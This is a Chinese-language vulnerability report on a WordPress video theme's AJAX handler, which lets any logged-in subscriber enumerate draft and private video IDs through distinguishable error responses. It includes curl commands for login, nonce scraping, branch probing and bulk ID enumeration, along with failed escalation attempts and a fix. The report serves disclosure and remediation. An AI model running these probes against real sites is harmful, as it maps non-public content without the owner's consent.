# Bands Video `hpod_get_embed_url` post_id 存在性 oracle（低危信息暴露）

## 1. 结论
`/wp-admin/admin-ajax.php?action=hpod_get_embed_url` 仅校验两件事：调用者是已登录用户（任意 subscriber 即可），以及 `nonce` 属于页面公开下发的 `hpodPlayer.nonce`。**不校验对目标 `post_id` 的读权限**。

对三种输入服务端走三条不同路径，响应可逐字节区分：

| post_id 类型 | 服务端行为 | 响应体 |
|---|---|---|
| 公开 `hpod_video` | 签发 embed URL | `200 {"success":true,"data":{"embed_url":"https://embed.vhx.tv/videos/<vid>?authorization=..."}}` |
| 草稿 / 私有 `hpod_video` | **仍解析该 post 并调用 VHX 上游 API**，把上游错误原文回显 | `200 {"success":false,"data":{"message":"API error (HTTP 403): Customer does not have access to video (403)"}}` |
| 不存在 id / 隐藏媒体 | 本地判定，不发上游 | `200 {"success":false,"data":{"message":"Invalid video."}}` |

⇒ 低权订阅者可判定非公开 `hpod_video` 对象是否存在（存在性 oracle），并获得 id→对象的映射；同时服务端上游 API 的错误文本被原样暴露给低权用户。**影响上限为元数据级**：任何分支都拿不到非公开视频的 embed_url / signed URL / 草稿正文 / VHX 视频 id。

## 2. 前置条件
1. 目标为 WordPress + Bands Video child theme（`/video/<slug>/` 页面内联 `window.hpodPlayer = {"ajaxUrl":..., "nonce":"..."}`）。
2. 一个自助注册的订阅者账号，零特权即可（本例 id=26，注册走站内漏斗）。
3. `nonce` 必须放在 **POST body**；放 GET query 一律 `Security check failed.`，且 nonce 约 1 小时轮换。
4. 请求节奏控制（站点在 VIP/边缘代理后，建议单线程 ≥3s 间隔）。

## 3. 复现步骤

### 3.1 登录建会话
```bash
curl -sS -c cj.txt -A "$UA" https://<HOST>/wp-login.php -o /dev/null
curl -sS -b cj.txt -c cj.txt -A "$UA" \
  -d 'log=<USER>&pwd=<PASS>&wp-submit=Log+In&testcookie=1' \
  https://<HOST>/wp-login.php -o /dev/null
# 期望 302 -> /wp-admin/profile.php；cj.txt 内含 wordpress_logged_in_* / wordpress_sec_*
```

### 3.2 取 nonce（公开视频页，无需特权）
```bash
curl -sS -b cj.txt -A "$UA" https://<HOST>/video/<public-slug>/ \
 | grep -oE 'hpodPlayer *= *\{[^}]*\}' | grep -oE '"nonce":"[0-9a-f]+"'
```

### 3.3 三分支取证
```http
POST /wp-admin/admin-ajax.php HTTP/1.1
Host: <HOST>
Content-Type: application/x-www-form-urlencoded

action=hpod_get_embed_url&nonce=<NONCE>&post_id=<ID>
```
```bash
# ① 阳性正控：已知公开视频
curl -sS -b cj.txt -A "$UA" -d "action=hpod_get_embed_url&nonce=$NONCE&post_id=1529" \
  https://<HOST>/wp-admin/admin-ajax.php
# -> 200 {"success":true,"data":{"embed_url":"https://embed.vhx.tv/videos/4278907?authorization=..."}}

# ② 草稿/私有：走服务端解析 + VHX 上游调用
curl -sS -b cj.txt -A "$UA" -d "action=hpod_get_embed_url&nonce=$NONCE&post_id=1349" \
  https://<HOST>/wp-admin/admin-ajax.php
# -> 200 {"success":false,"data":{"message":"API error (HTTP 403): Customer does not have access to video (403)"}}

# ③ 阴性对照：不存在 id
curl -sS -b cj.txt -A "$UA" -d "action=hpod_get_embed_url&nonce=$NONCE&post_id=999999" \
  https://<HOST>/wp-admin/admin-ajax.php
# -> 200 {"success":false,"data":{"message":"Invalid video."}}
```
② 与 ③ 的响应体长度/哈希不同（本例 105B vs 53B；sha256 前 16 位 4abfd4103e1adbe9 vs 63131090d3b6bdb8），可稳定分桶。

### 3.4 批量枚举
同一 nonce 对连号 `post_id` 循环发（间隔 ≥3s），按三种响应分桶。实测扫 1340–1370 共 31 个 id：9 个草稿 id（1349/1350/1351/1353/1355/1357/1359/1361/1363）全部命中 VHX 403 分支，1 个公开可播，其余 21 个为 `Invalid video.`。

## 4. 阴性对照与判据
- **匿名态**：无论带匿名页面取到的 nonce，`action=hpod_get_embed_url` 均 `400`、正文 1 字节 `"0"` → `wp_ajax_nopriv_` 未注册，必须登录。
- **错误 nonce**（如 `deadbeef00`）：`200 {"success":false,"data":{"message":"Security check failed."}}`。
- **GET 传参**：同样 `Security check failed.` → nonce 只在 POST body 生效。
- **同组动作 `hpod_track_video_play`**：登录+正确 nonce 仍 `400 "0"`，未注册，不构成暴露面（不要把它当成同一条漏洞的扩展）。

## 5. 提权尝试（已证否，勿重复投入）
对草稿 `post_id` 追加参数试图换取播放凭证，全部仍返回同一条 VHX 403：
- `preview=1&preview_id=<草案id>`
- `post_status=publish&status=publish`
- `video_id=<公开视频的 VHX id>`
- `post_id[]=<id>`（数组）→ 走本地分支 `Invalid video.`

未取得任何 `embed_url` / signed URL / 草稿正文 / 标题外的字段。

## 6. 影响与修复
- 影响：低危信息暴露（元数据级对象存在性 + 上游 API 错误原文外泄）。对「进后台 / 导出用户数据 / 改余额 / 提现 / 拿私钥」无贡献，不构成写面或执行面。
- 修复：对目标 `post_id` 增加能力/状态校验（`current_user_can('read_post', $post_id)`，或仅允许 `post_status=publish`）；上游 VHX 错误文本统一为通用失败文案，消除分支差异。

## 7. 注意
- 该 handler 只有在「已登录」态可达，所以一切「匿名就能打」的判断都是错的，先看是否 400 `"0"`。
- nonce 失效会伪装成业务失败，务必用正控（公开视频）先确认 nonce 活跃。
